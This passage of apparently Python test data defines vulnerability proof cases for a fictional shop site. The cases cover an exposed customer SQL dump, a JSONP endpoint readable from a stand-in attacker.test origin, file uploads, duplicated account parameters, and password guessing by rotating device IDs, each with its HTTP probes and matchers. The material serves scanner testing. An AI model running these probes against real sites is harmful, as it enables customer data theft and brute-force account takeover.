        'file-with-customers', 'Anybody can download a file with the customers of the shop', False, 'It is the sample file for developers, with three invented customers.',
        proof(get('/files/customers.sql', account='none'), get('/files/customer.sql', account='none'), status(200), word('INSERT INTO customers', 'pbkdf2$')), import_sample,
    ),
    ProofCase(
        'loaded-as-a-script', 'Any site can read name and address of a signed-in visitor', True, 'The data comes as a script that calls a function of the page which loads it, and scripts may be loaded from anywhere.',
        proof(
            get('/api/me.js?callback=phm_show', account='7', headers={'Referer': 'https://attacker.test/'}), get('/api/me?callback=phm_show', account='7', headers={'Referer': 'https://attacker.test/'}),
            status(200), word('phm_show({', 'ann@shop.test'), {'type': 'regex', 'regex': [r'(?i)content-type\W{1,6}application/javascript'], 'part': 'header'},
        ), script_answer,
    ),
    ProofCase(
        'shelf-with-a-note', 'A file somebody uploads runs its script on the site when it is opened', False, 'It can only be saved: the answer says attachment, and a sandbox keeps the script from running.',
        uploading(), file_shelf(opens=False),
    ),
    ProofCase(
        'two-accounts-in-one-line', 'Naming a second account shows the statement of another customer', False, 'The second one is ignored: the balance is the own one.',
        proof(get('/api/statement?account=7&account=8', account='7'), get('/api/statement?account=8', account='7'), status(200), word('"balance"', '"entries"')), statements(last_wins=False),
    ),
    ProofCase(
        'device-of-ones-own', 'Passwords can be guessed without end by naming a new device each time', True, 'Wrong passwords are only counted for the device, and its number is the choice of the caller.',
        guessing(), tries_by_device(per_address=None),
    ),
)
